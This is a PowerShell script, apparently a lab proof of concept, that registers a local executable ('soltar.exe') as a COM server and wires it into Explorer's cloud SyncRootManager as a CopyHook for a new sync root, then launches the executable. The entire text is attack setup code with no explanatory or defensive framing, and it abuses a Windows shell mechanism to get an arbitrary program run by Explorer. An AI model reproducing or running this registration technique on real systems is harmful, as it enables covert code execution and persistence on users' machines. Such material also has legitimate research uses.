$ErrorActionPreference = 'Continue'
"Windows: " + (Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion' | ForEach-Object { "$($_.DisplayVersion) $($_.CurrentBuild).$($_.UBR)" })
$raiz = "$env:USERPROFILE\labho\nuvem"; New-Item -ItemType Directory -Force $raiz | Out-Null
$h = '{5A5E1B7C-0001-4A2D-9F0A-3C6D1E2F4B5A}'; $sid = [Security.Principal.WindowsIdentity]::GetCurrent().User.Value; $id = "Lab!$sid!y"
foreach ($q in 'HKLM:\SOFTWARE\Classes\CLSID') { New-Item -Force "$q\$h\LocalServer32" | Out-Null; Set-Item "$q\$h" 'Lab CopyHook'; Set-Item "$q\$h\LocalServer32" "`"$PSScriptRoot\soltar.exe`"" }
$k = "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\SyncRootManager\$id"; New-Item -Force "$k\UserSyncRoots" | Out-Null
New-ItemProperty $k Flags -Value 1058 -PropertyType DWord | Out-Null; New-ItemProperty $k CopyHook -Value $h | Out-Null; New-ItemProperty $k DisplayNameResource -Value 'Lab' | Out-Null; New-ItemProperty $k IconResource -Value '%SystemRoot%\system32\shell32.dll,1' | Out-Null; New-ItemProperty "$k\UserSyncRoots" $sid -Value $raiz | Out-Null
(Get-Content "$PSScriptRoot\soltar.cpp" -Raw) | Out-Null
& "$PSScriptRoot\soltar.exe" h "" $id
